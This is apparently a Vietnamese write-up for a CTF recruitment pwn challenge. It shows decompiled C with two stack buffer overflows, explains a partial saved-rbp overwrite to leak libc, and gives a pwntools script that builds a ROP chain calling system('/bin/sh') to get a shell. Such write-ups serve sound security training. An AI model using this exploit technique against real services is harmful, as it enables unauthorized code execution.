# Kcsc recruitment
## Source code
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  setvbuf(_bss_start, 0, 2, 0);
  setvbuf(stdin, 0, 2, 0);
  puts("+----------------------------------------------+");
  puts("|     Chao mung den voi KSCS Recruitment !     |");
  puts("+----------------------------------------------+");
  show_profile();
  return 0;
}
__int64 show_profile()
{
  char s[32]; // [rsp+0h] [rbp-C0h] BYREF
  char v2[32]; // [rsp+20h] [rbp-A0h] BYREF
  char v3[64]; // [rsp+40h] [rbp-80h] BYREF
  char v4[64]; // [rsp+80h] [rbp-40h] BYREF

  memset(s, 0, 0xC0u);
  strcpy(s, "guest");
  strcpy(v2, "guest@kscs.local");
  strcpy(v3, "pwn player");
  strcpy(v4, "hello");
  printf("Feedback: ");
  read_feedback();
  puts("Ho so cua ban:");
  printf("  Ten    : %s\n", s);
  printf("  Email  : %s\n", v2);
  printf("  Bio    : %s\n", v3);
  printf("  Ghi chu: %s\n", v4);
  printf("Xac nhan: ");
  return confirm();
}
ssize_t read_feedback()
{
  _BYTE buf[192]; // [rsp+0h] [rbp-C0h] BYREF

  return read(0, buf, 0xC8u);
}
__int64 confirm()
{
  _BYTE v1[192]; // [rsp+0h] [rbp-C0h] BYREF

  return input(v1, 232);
}
```
Code của bài khá đơn giản và ngắn gọn
## Bug
Bài có 2 chỗ buffer overflow, chỗ đầu tiên là tại hàm `read feedback` chỗ thứ hai là hàm `confirm`. 

<img width="850" height="205" alt="image" src="https://github.com/user-attachments/assets/7cc1a267-47d8-41d2-bc88-b97a9cdcce64" />

<img width="709" height="251" alt="image" src="https://github.com/user-attachments/assets/ad717c6e-729e-4a71-86d7-862f399142de" />

## How to solve
Với hàm `read feedback` ta chỉ có thể đè được saved rbp và nếu để ý thì ở hàm `show profile` nó sẽ dựa vào saved rbp và trừ lên trên để leak ra; vậy nếu ta đè LSB của saved rbp thành một giá trị khác thì có khả năng nó sẽ rơi vào chỗ có libc và leak ra. Mình chỉ dám nói là có khả năng leak ra được libc là bởi vì stack không giống như libc và binary, địa chỉ của stack sẽ random luôn 1.5 byte LSB.Tuy nhiên nếu ta brute force bằng cách tại buffer overflow ở hàm `confirm` ta cho nó tiếp tục nhảy lại vào main và thay đổi giá trị saved rbp thành một cái khác nữa thì cũng sẽ đến lúc nó leak được ra libc thôi. 
- Hướng giải hiện tại của em là như vậy và chỉ cần leak được libc và set up ropchain sau đó đè saved rip để nó ret vào là xong. Tuy nhiên giờ đã là 12 giờ đúng ngày 23 tháng 12 năm 2026 rồi nên em phải nộp wu đây ạ 
## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./chall_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

# for i in range (100):
if args.REMOTE:
    p = remote('127.0.0.1', 1337)
else:
    p = process(exe.path)
input()
sa(b'Feedback: ',b'a'*192+p8(0x88))
s(b'a'*200+p8(0xb6))
ru(b'  Ten    : ')
libc_leak=u64(r(6)+b'\0'*2)
print('libc leak:',hex(libc_leak))
libc.address=libc_leak-0x2055c0
print('libc base:',hex(libc.address))
poprdi=libc.address+0x000000000010f84b
binsh=next(libc.search(b'/bin/sh'))
system=libc.sym['system']
ret=libc.address+0x0000000000028a92
sa(b'Feedback: ',b'a'*192)
payload=p64(poprdi)+p64(binsh)+p64(ret)+p64(system)
s(b'a'*200+payload)
ia()

```
